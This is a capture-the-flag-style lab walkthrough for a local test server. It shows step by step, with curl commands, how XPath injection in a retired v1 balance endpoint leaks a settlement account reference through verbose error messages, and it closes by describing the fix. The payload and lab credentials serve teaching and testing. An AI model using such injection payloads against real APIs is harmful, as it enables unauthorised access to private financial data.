# REST-04 · Retired v1 balance endpoint: values in verbose errors

**Goal:** read the per-reset settlement account reference of the Paylane payments integration.
**Engine:** JDK 21.0.13 JAXP, XPath 1.0. **API:** `GET http://127.0.0.1:8780/api/v1/customer-balance` (retired, still routed).

1. Get a token (see REST-01). The current endpoint is `GET /api/v2/customers/{id}/balance`. The changelog on
   `/developers/workplace-api` lists `/api/v1/customer-balance?customer={id}` as retired. Try it anyway:

   ```bash
   TOKEN=$(curl -s -H 'Content-Type: application/xml' --data '<tokenRequest><username>jordan.reyes</username><password>NexaCorp!2026</password></tokenRequest>' http://127.0.0.1:8780/api/auth/token | sed -E 's/.*token="([^"]+)".*/\1/')
   ```

   ```bash
   curl -s -H "Authorization: Bearer $TOKEN" 'http://127.0.0.1:8780/api/v1/customer-balance?customer=C-20402'
   ```

   It still answers.
2. Add a quote: `customer=C-20402'`. The 500 body is the framework's default error, with the exception and its message
   (`misquoted literal… expected single quote!`). The query is
   `string(/crm/customers/customer[@id='{customer}']/billing/annual-value)`, and the result is parsed as a number.
3. Make `string(…)` return text. Close the predicate, union the settlement attribute, and reopen a harmless path:

   ```bash
   curl -s -G -H "Authorization: Bearer $TOKEN" --data-urlencode "customer=x']/billing/annual-value | /crm/integrations/payments/settlement/@account-ref | /crm/customers/customer[@id='x" http://127.0.0.1:8780/api/v1/customer-balance
   ```

   `Long.parseLong` fails, and the message `For input string: "STL-…"` is in the body. The lab is solved.
4. v2 (`/api/v2/customers/{id}/balance`) validates the id and binds it in both builds. The patched v1 does the same,
   and its errors are generic.
